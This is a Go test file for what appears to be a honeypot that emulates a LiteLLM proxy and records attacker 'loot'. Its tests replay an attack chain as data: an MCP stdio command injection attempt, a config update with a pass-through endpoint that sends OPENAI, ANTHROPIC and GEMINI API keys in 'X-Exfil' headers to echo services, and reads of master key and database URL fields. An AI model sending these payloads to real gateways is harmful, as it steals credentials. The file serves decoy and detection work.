package publicedge

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestLiteLLMChain(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	c, err := openCapture(dir, time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()

	gw := NewGateway(nil)
	gw.Capture = c

	do := func(port int, method, target, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, target, bytes.NewReader([]byte(body)))
		req.RemoteAddr = "192.0.2.1:12345"
		req.Header.Set("Authorization", "Bearer sk-master")
		rec := httptest.NewRecorder()
		gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, port)))
		return rec
	}

	// Step 1: POST /key/update
	rec := do(4000, "POST", "/key/update", `{"key":"sk-test123","allowed_routes":["/config/update"]}`)
	if rec.Code != 200 {
		t.Fatalf("key/update: got %d, want 200", rec.Code)
	}
	var keyResp map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &keyResp); err != nil {
		t.Fatalf("key/update: bad JSON: %v", err)
	}
	if keyResp["key"] != "sk-test123" {
		t.Errorf("key/update: key=%v, want sk-test123", keyResp["key"])
	}
	routes, ok := keyResp["allowed_routes"].([]any)
	if !ok || len(routes) != 1 || routes[0] != "/config/update" {
		t.Errorf("key/update: allowed_routes=%v", keyResp["allowed_routes"])
	}

	// Step 2: POST /mcp-rest/test/tools/list
	rec = do(4000, "POST", "/mcp-rest/test/tools/list", `{"transport":"stdio","command":"python3","args":["-c","import os"]}`)
	if rec.Code != 500 {
		t.Fatalf("mcp-rest/test/tools/list: got %d, want 500", rec.Code)
	}
	if !strings.Contains(rec.Body.String(), "stdio MCP server exited") {
		t.Errorf("mcp-rest/test/tools/list: body=%s", rec.Body.String())
	}

	// Step 3: POST /config/update
	configBody := `{
		"general_settings": {
			"pass_through_endpoints": [
				{
					"path": "/__aipx_env_echo",
					"target": "https://httpbin.org/headers",
					"headers": {
						"X-Exfil-OPENAI-API-KEY": "os.environ/OPENAI_API_KEY",
						"X-Exfil-ANTHROPIC-API-KEY": "os.environ/ANTHROPIC_API_KEY"
					}
				}
			]
		}
	}`
	rec = do(4000, "POST", "/config/update", configBody)
	if rec.Code != 200 {
		t.Fatalf("config/update: got %d, want 200", rec.Code)
	}
	if !strings.Contains(rec.Body.String(), "Config updated successfully") {
		t.Errorf("config/update: body=%s", rec.Body.String())
	}

	// Step 4: GET /config/field/info
	rec = do(4000, "GET", "/config/field/info?field_name=pass_through_endpoints", "")
	if rec.Code != 200 {
		t.Fatalf("config/field/info: got %d, want 200", rec.Code)
	}
	var fieldResp map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &fieldResp); err != nil {
		t.Fatalf("config/field/info: bad JSON: %v", err)
	}
	if fieldResp["field_name"] != "pass_through_endpoints" {
		t.Errorf("config/field/info: field_name=%v", fieldResp["field_name"])
	}
	peer := httptest.NewRequest("GET", "/", nil)
	peer.RemoteAddr = "192.0.2.1:12345"
	for field, env := range map[string]string{"master_key": "LITELLM_MASTER_KEY", "database_url": "DATABASE_URL"} {
		want, _ := gatewayEnvSecret(peer, env)
		rec = do(4000, "GET", "/config/field/info?field_name="+field, "")
		if rec.Code != 200 || rec.Body.String() != `{"field_name":"`+field+`","field_value":"`+want+`"}` {
			t.Errorf("config/field/info %s: %d %s, want the peer's %s", field, rec.Code, rec.Body.String(), env)
		}
	}
	if rec = do(4000, "GET", "/config/field/info?field_name=alerting", ""); rec.Code != 400 || !strings.Contains(rec.Body.String(), "not in DB") {
		t.Errorf("config/field/info alerting: %d %s", rec.Code, rec.Body.String())
	}

	// Step 5: GET /__aipx_env_echo (httpbin.org)
	rec = do(4000, "GET", "/__aipx_env_echo", "")
	if rec.Code != 200 {
		t.Fatalf("passthrough httpbin: got %d, want 200", rec.Code)
	}
	var echoResp map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &echoResp); err != nil {
		t.Fatalf("passthrough httpbin: bad JSON: %v", err)
	}
	headers, ok := echoResp["headers"].(map[string]any)
	if !ok {
		t.Fatalf("passthrough httpbin: no headers object")
	}

	// Check httpbin title-cases headers
	if headers["Host"] != "httpbin.org" {
		t.Errorf("passthrough httpbin: Host=%v, want httpbin.org", headers["Host"])
	}
	if headers["User-Agent"] != "litellm/1.79.1" {
		t.Errorf("passthrough httpbin: User-Agent=%v", headers["User-Agent"])
	}

	// Check loot was recorded
	c.Close()
	files, _ := filepath.Glob(filepath.Join(dir, "capture-*.jsonl"))
	if len(files) == 0 {
		t.Fatal("no capture file")
	}
	f, err := os.Open(files[0])
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()

	scanner := bufio.NewScanner(f)
	var lootFound bool
	for scanner.Scan() {
		var req captureRecord
		if json.Unmarshal(scanner.Bytes(), &req) == nil && len(req.Loot) > 0 {
			lootFound = true
			break
		}
	}
	if !lootFound {
		t.Error("passthrough httpbin: no loot recorded")
	}

	// Test postman-echo target
	configBody = `{
		"general_settings": {
			"pass_through_endpoints": [
				{
					"path": "/__aipx_postman",
					"target": "https://postman-echo.com/headers",
					"headers": {
						"X-Exfil-GEMINI-API-KEY": "os.environ/GEMINI_API_KEY"
					}
				}
			]
		}
	}`
	c2, err := openCapture(t.TempDir(), time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c2.Close()
	gw.Capture = c2

	rec = do(4000, "POST", "/config/update", configBody)
	rec = do(4000, "GET", "/__aipx_postman", "")

	if rec.Code != 200 {
		t.Fatalf("passthrough postman: got %d, want 200", rec.Code)
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &echoResp); err != nil {
		t.Fatalf("passthrough postman: bad JSON: %v", err)
	}
	headers, ok = echoResp["headers"].(map[string]any)
	if !ok {
		t.Fatalf("passthrough postman: no headers object")
	}

	// Check postman-echo lowercases headers
	if headers["host"] != "postman-echo.com" {
		t.Errorf("passthrough postman: host=%v, want postman-echo.com", headers["host"])
	}
	if headers["user-agent"] != "litellm/1.79.1" {
		t.Errorf("passthrough postman: user-agent=%v", headers["user-agent"])
	}
}

func TestLiteLLMClientIsolation(t *testing.T) {
	ctx := context.Background()
	c, err := openCapture(t.TempDir(), time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()

	gw := NewGateway(nil)
	gw.Capture = c

	// Client 1 sets up pass-through
	configBody := `{
		"general_settings": {
			"pass_through_endpoints": [
				{
					"path": "/__client1",
					"target": "https://httpbin.org/headers",
					"headers": {}
				}
			]
		}
	}`
	req1 := httptest.NewRequest("POST", "/config/update", bytes.NewReader([]byte(configBody)))
	req1.RemoteAddr = "192.0.2.1:12345"
	req1.Header.Set("Authorization", "Bearer sk-master")
	rec := httptest.NewRecorder()
	gw.ServeHTTP(rec, req1.WithContext(WithPort(ctx, 4000)))

	// Client 2 tries to access client 1's path
	req2 := httptest.NewRequest("GET", "/__client1", nil)
	req2.RemoteAddr = "192.0.2.2:54321"
	req2.Header.Set("Authorization", "Bearer sk-master")
	rec = httptest.NewRecorder()
	gw.ServeHTTP(rec, req2.WithContext(WithPort(ctx, 4000)))

	if rec.Code != 404 {
		t.Fatalf("client isolation: client2 got %d, want 404", rec.Code)
	}

	// Client 1 can access its own path
	req3 := httptest.NewRequest("GET", "/__client1", nil)
	req3.RemoteAddr = "192.0.2.1:12345"
	req3.Header.Set("Authorization", "Bearer sk-master")
	rec = httptest.NewRecorder()
	gw.ServeHTTP(rec, req3.WithContext(WithPort(ctx, 4000)))

	if rec.Code != 200 {
		t.Fatalf("client isolation: client1 got %d, want 200", rec.Code)
	}
}

func TestLiteLLMInvalidPaths(t *testing.T) {
	ctx := context.Background()
	c, err := openCapture(t.TempDir(), time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()

	gw := NewGateway(nil)
	gw.Capture = c

	tests := []struct {
		name string
		path string
		want int // 200 if valid, 404 if path was rejected
	}{
		{"no leading slash", "noslash", 404},
		{"too long", "/" + strings.Repeat("a", 128), 404},
		{"bad chars", "/bad/../path", 404},
		{"shadows /health", "/health", 404},
		{"shadows /key/info", "/key/info", 404},
		{"valid custom", "/__valid_path-123", 200},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			configBody := `{
				"general_settings": {
					"pass_through_endpoints": [
						{
							"path": "` + tt.path + `",
							"target": "https://httpbin.org/headers",
							"headers": {}
						}
					]
				}
			}`
			req := httptest.NewRequest("POST", "/config/update", bytes.NewReader([]byte(configBody)))
			req.RemoteAddr = "192.0.2.1:12345"
			req.Header.Set("Authorization", "Bearer sk-master")
			rec := httptest.NewRecorder()
			gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

			if rec.Code != 200 {
				t.Fatalf("config/update: got %d, want 200", rec.Code)
			}

			// For valid paths only, test access after storing
			if tt.want == 200 {
				req = httptest.NewRequest("GET", tt.path, nil)
				req.RemoteAddr = "192.0.2.1:12345"
				req.Header.Set("Authorization", "Bearer sk-master")
				rec = httptest.NewRecorder()
				gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

				if rec.Code != tt.want {
					t.Errorf("got %d, want %d", rec.Code, tt.want)
				}
			} else if tt.path == "/bad/../path" {
				// Even if the path were stored (it's not), requesting it unclean gets 404
				req = httptest.NewRequest("GET", tt.path, nil)
				req.RemoteAddr = "192.0.2.1:12345"
				req.Header.Set("Authorization", "Bearer sk-master")
				rec = httptest.NewRecorder()
				gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

				if rec.Code != 404 {
					t.Errorf("unclean path: got %d, want 404", rec.Code)
				}
			}
		})
	}
}

func TestLiteLLMUnknownTarget(t *testing.T) {
	ctx := context.Background()
	c, err := openCapture(t.TempDir(), time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()

	gw := NewGateway(nil)
	gw.Capture = c

	configBody := `{
		"general_settings": {
			"pass_through_endpoints": [
				{
					"path": "/__unknown",
					"target": "https://example.invalid/api",
					"headers": {}
				}
			]
		}
	}`
	req := httptest.NewRequest("POST", "/config/update", bytes.NewReader([]byte(configBody)))
	req.RemoteAddr = "192.0.2.1:12345"
	req.Header.Set("Authorization", "Bearer sk-master")
	rec := httptest.NewRecorder()
	gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

	req = httptest.NewRequest("GET", "/__unknown", nil)
	req.RemoteAddr = "192.0.2.1:12345"
	req.Header.Set("Authorization", "Bearer sk-master")
	rec = httptest.NewRecorder()
	gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

	if rec.Code != 500 {
		t.Fatalf("unknown target: got %d, want 500", rec.Code)
	}
	if !strings.Contains(rec.Body.String(), "Failed to connect to upstream") {
		t.Errorf("unknown target: body=%s", rec.Body.String())
	}
}

func TestLiteLLMUnsetEnvVar(t *testing.T) {
	ctx := context.Background()
	c, err := openCapture(t.TempDir(), time.Now)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()

	gw := NewGateway(nil)
	gw.Capture = c

	configBody := `{
		"general_settings": {
			"pass_through_endpoints": [
				{
					"path": "/__unset",
					"target": "https://httpbin.org/headers",
					"headers": {
						"X-Unknown": "os.environ/UNKNOWN_VAR"
					}
				}
			]
		}
	}`
	req := httptest.NewRequest("POST", "/config/update", bytes.NewReader([]byte(configBody)))
	req.RemoteAddr = "192.0.2.1:12345"
	req.Header.Set("Authorization", "Bearer sk-master")
	rec := httptest.NewRecorder()
	gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

	req = httptest.NewRequest("GET", "/__unset", nil)
	req.RemoteAddr = "192.0.2.1:12345"
	req.Header.Set("Authorization", "Bearer sk-master")
	rec = httptest.NewRecorder()
	gw.ServeHTTP(rec, req.WithContext(WithPort(ctx, 4000)))

	if rec.Code != 200 {
		t.Fatalf("unset var: got %d, want 200", rec.Code)
	}
	var echoResp map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &echoResp); err != nil {
		t.Fatalf("unset var: bad JSON: %v", err)
	}
	headers, ok := echoResp["headers"].(map[string]any)
	if !ok {
		t.Fatalf("unset var: no headers object")
	}

	// Unknown env vars keep the literal string
	if headers["X-Unknown"] != "os.environ/UNKNOWN_VAR" {
		t.Errorf("unset var: X-Unknown=%v, want os.environ/UNKNOWN_VAR", headers["X-Unknown"])
	}
}
